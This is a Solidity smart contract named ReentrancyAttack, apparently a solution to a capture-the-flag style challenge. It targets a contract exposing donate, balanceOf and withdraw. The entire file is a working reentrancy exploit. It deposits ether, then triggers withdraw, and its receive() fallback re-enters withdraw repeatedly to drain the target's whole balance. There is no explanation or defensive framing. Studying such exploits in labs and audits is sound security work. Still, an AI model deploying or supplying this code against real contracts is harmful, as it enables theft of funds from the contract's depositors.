// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface ITarget {
    function donate(address _to) external payable;
    function balanceOf(address _who) external view returns (uint256);
    function withdraw(uint256 _amount) external;
}

contract ReentrancyAttack {
    ITarget public target;

    constructor(address targetAddress) payable {
        target = ITarget(targetAddress);
    }

    function initialDonate() external {
        target.donate{value: address(this).balance}(address(this));
    }

    function initialWithdraw() external {
        target.withdraw(target.balanceOf(address(this)));
    }

    receive() external payable {
        uint256 myBalance = target.balanceOf(address(this));
        uint256 targetBalance = address(target).balance;

        if (targetBalance >= myBalance) {
            target.withdraw(myBalance);
        } else if (targetBalance > 0) {
            target.withdraw(targetBalance);
        }
    }
}
